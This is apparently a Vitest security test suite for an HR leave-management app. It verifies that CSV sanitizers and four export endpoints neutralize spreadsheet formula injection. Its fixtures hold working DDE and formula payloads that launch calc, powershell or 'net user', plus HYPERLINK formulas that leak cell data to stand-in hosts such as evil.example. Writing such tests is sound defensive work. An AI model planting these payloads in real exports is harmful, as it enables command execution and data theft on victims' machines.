/**
 * Stage 4 Security Pentest & Acceptance Suite — CSV Formula Injection (CWE-1236 / SEC-06)
 *
 * Verifies that:
 * 1. `sanitizeCsvString` & `escapeCsvValue` neutralize `=CMD(...)`, DDE payloads (`=cmd|'/C calc'!A0`),
 *    `+`, `-`, `@`, `|`, Tab (`\t`), CR (`\r`), newline/Unicode-whitespace-padded formulas (`\n=CMD(...)`,
 *    `\u00A0=CMD(...)`) by prepending a literal single quote (`'`), while properly doubling embedded quotes `"`
 *    and keeping numbers, booleans, and safe strings untouched.
 * 2. All 4 live CSV export APIs in the system:
 *    - `GET /api/leaves/export` (including live `POST /api/leaves` submission with `=CMD(...)` reason)
 *    - `GET /api/employees/export`
 *    - `GET /api/audit-logs/export`
 *    - `GET /api/reports/monthly-summary/export`
 *    strictly neutralize every injected cell with a leading `'` and preserve the UTF-8 BOM (`\uFEFF`).
 */
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import request from 'supertest';
import bcrypt from 'bcryptjs';
import app from '../../server.js';
import { sequelize } from '../config/database.js';
import { Department, User, LeaveRequest, AuditLog } from '../models/index.js';
import { escapeCsvValue, sanitizeCsvString } from '../utils/csv.js';

describe('CSV Formula Injection Sanitizer Unit Tests — =CMD(...) & OWASP CWE-1236 (SEC-06)', () => {
  it('neutralizes =CMD(...) and all OWASP CWE-1236 spreadsheet formula / DDE prefixes with leading single quote', () => {
    expect(sanitizeCsvString('=CMD("calc.exe")')).toBe('\'=CMD("calc.exe")');
    expect(escapeCsvValue('=CMD("calc.exe")')).toBe('"\'=CMD(""calc.exe"")"');
    expect(escapeCsvValue('=CMD(\'/C powershell -ep bypass\'!A0)')).toBe(
      '"\'=CMD(\'/C powershell -ep bypass\'!A0)"'
    );
    expect(escapeCsvValue('=cmd|\'/C calc\'!A0')).toBe('"\'=cmd|\'/C calc\'!A0"');
    expect(escapeCsvValue('+CMD("whoami")')).toBe('"\'+CMD(""whoami"")"');
    expect(escapeCsvValue('+SUM(A1:A10)')).toBe('"\'+SUM(A1:A10)"');
    expect(escapeCsvValue('-2+3+CMD(\'/C calc\'!A0)')).toBe('"\'-2+3+CMD(\'/C calc\'!A0)"');
    expect(escapeCsvValue('@SUM(1+1)*cmd|\'/C calc\'!A0')).toBe('"\'@SUM(1+1)*cmd|\'/C calc\'!A0"');
    expect(escapeCsvValue('|cmd|\'/C calc\'!A0')).toBe('"\'|cmd|\'/C calc\'!A0"');
    expect(escapeCsvValue('\t=CMD("calc")')).toBe('"\'\t=CMD(""calc"")"');
    expect(escapeCsvValue('\r=CMD("calc")')).toBe('"\'\r=CMD(""calc"")"');
    expect(escapeCsvValue('\n=CMD("calc")')).toBe('"\'\n=CMD(""calc"")"');
    expect(escapeCsvValue('   =CMD("calc")')).toBe('"\'   =CMD(""calc"")"');
    expect(escapeCsvValue('\u00A0=CMD("calc")')).toBe('"\'\u00A0=CMD(""calc"")"');
  });

  it('escapes embedded double quotes alongside =HYPERLINK / =CMD formula neutralization', () => {
    expect(escapeCsvValue('=HYPERLINK("http://evil.test","ok")')).toBe(
      '"\'=HYPERLINK(""http://evil.test"",""ok"")"'
    );
  });

  it('leaves safe text, null/undefined, boolean, and numeric primitives untouched', () => {
    expect(escapeCsvValue(null)).toBe('""');
    expect(escapeCsvValue(undefined)).toBe('""');
    expect(escapeCsvValue('Nghi phep nam binh thuong (dau = o giua chuoi)')).toBe(
      '"Nghi phep nam binh thuong (dau = o giua chuoi)"'
    );
    expect(escapeCsvValue(-5)).toBe('"-5"');
    expect(escapeCsvValue(12.5)).toBe('"12.5"');
    expect(escapeCsvValue(true)).toBe('"true"');
  });
});

describe('Live CSV Export Endpoints Pentest PoC — All 4 Export APIs (SEC-06 / Stage 4)', () => {
  let adminCookie = null;
  let empCookie = null;
  let dept = null;
  let emp = null;

  beforeAll(async () => {
    await sequelize.sync({ force: true });

    dept = await Department.create({
      code: '=CMD-DEPT',
      name: '=CMD("calc.exe") Xuong Co Khi',
      description: 'Testing CSV formula neutralization across all 4 exports'
    });

    const adminUser = await User.create({
      employee_code: 'ADM-CSV-01',
      full_name: 'Admin CSV',
      email: 'admin.csv@fusheng.com.vn',
      password: await bcrypt.hash('Admin@123', 10),
      role: 'admin',
      department_id: dept.id,
      status: 'active',
      must_change_password: false
    });

    emp = await User.create({
      employee_code: 'EMP-CSV-01',
      full_name: '@cmd|\'/C calc\'!A0',
      email: 'emp.csv@fusheng.com.vn',
      phone: '+84901234567',
      position: '=CMD("net user")',
      password: await bcrypt.hash('ValidPass@123', 10),
      role: 'employee',
      department_id: dept.id,
      status: 'active',
      must_change_password: false
    });

    await LeaveRequest.create({
      user_id: emp.id,
      request_type: 'leave',
      leave_type: 'annual',
      start_date: '2026-11-10',
      end_date: '2026-11-11',
      day_count: 2,
      reason: '=HYPERLINK("http://evil.example/leak?x="&A2,"Click me")',
      manager_comment: '-CMD("/C calc")',
      status: 'pending'
    });

    await AuditLog.create({
      user_id: adminUser.id,
      action: '=CMD("powershell.exe")',
      entity_type: '+SYSTEM_ENTITY',
      entity_id: emp.id,
      ip_address: '127.0.0.1',
      request_id: '-CMD-REQ-TRACE-01',
      details: '=CMD("whoami")'
    });

    const adminLogin = await request(app)
      .post('/api/auth/login')
      .send({ email: 'admin.csv@fusheng.com.vn', password: 'Admin@123' });
    adminCookie = adminLogin.headers['set-cookie'];

    const empLogin = await request(app)
      .post('/api/auth/login')
      .send({ email: 'emp.csv@fusheng.com.vn', password: 'ValidPass@123' });
    empCookie = empLogin.headers['set-cookie'];
  });

  afterAll(async () => {
    await sequelize.close();
  });

  it('1. neutralizes employee-submitted =CMD(...) leave reason in GET /api/leaves/export', async () => {
    // End-to-end Pentest PoC: employee submits a leave request via HTTP API with =CMD(...) payload in reason
    const submitRes = await request(app)
      .post('/api/leaves')
      .set('Cookie', empCookie)
      .send({
        request_type: 'leave',
        leave_type: 'sick',
        start_date: '2026-11-12',
        end_date: '2026-11-12',
        reason: '=CMD("/C calc.exe"!A0) Xin nghi om dot xuat'
      });
    expect(submitRes.status).toBe(201);

    const res = await request(app)
      .get('/api/leaves/export')
      .set('Cookie', adminCookie);

    expect(res.status).toBe(200);
    expect(res.text.startsWith('\uFEFF')).toBe(true);
    expect(res.text).toContain('"\'=CMD(""/C calc.exe""!A0) Xin nghi om dot xuat"');
    expect(res.text).toContain('"\'=HYPERLINK(""http://evil.example/leak?x=""&A2,""Click me"")"');
    expect(res.text).toContain('"\'-CMD(""/C calc"")"');
    expect(res.text).toContain('"\'@cmd|\'/C calc\'!A0"');
    expect(res.text).toContain('"\'=CMD(""calc.exe"") Xuong Co Khi"');
    expect(res.text).not.toContain(',"=CMD(');
  });

  it('2. neutralizes =CMD(...) and formula triggers in GET /api/employees/export', async () => {
    const res = await request(app)
      .get('/api/employees/export')
      .set('Cookie', adminCookie);

    expect(res.status).toBe(200);
    expect(res.text.startsWith('\uFEFF')).toBe(true);
    expect(res.text).toContain('"\'@cmd|\'/C calc\'!A0"');
    expect(res.text).toContain('"\'+84901234567"');
    expect(res.text).toContain('"\'=CMD(""net user"")"');
    expect(res.text).toContain('"\'=CMD-DEPT"');
    expect(res.text).not.toContain(',"=CMD');
  });

  it('3. neutralizes =CMD(...) and formula triggers in GET /api/audit-logs/export', async () => {
    const res = await request(app)
      .get('/api/audit-logs/export')
      .set('Cookie', adminCookie);

    expect(res.status).toBe(200);
    expect(res.text.startsWith('\uFEFF')).toBe(true);
    expect(res.text).toContain('"\'=CMD(""powershell.exe"")"');
    expect(res.text).toContain('"\'+SYSTEM_ENTITY"');
    expect(res.text).toContain('"\'-CMD-REQ-TRACE-01"');
    expect(res.text).not.toContain(',"=CMD(');
  });

  it('4. neutralizes =CMD(...) department fields in GET /api/reports/monthly-summary/export', async () => {
    const res = await request(app)
      .get('/api/reports/monthly-summary/export?year=2026')
      .set('Cookie', adminCookie);

    expect(res.status).toBe(200);
    expect(res.text.startsWith('\uFEFF')).toBe(true);
    expect(res.text).toContain('"\'=CMD-DEPT"');
    expect(res.text).toContain('"\'=CMD(""calc.exe"") Xuong Co Khi"');
    expect(res.text).not.toContain(',"=CMD');
  });
});
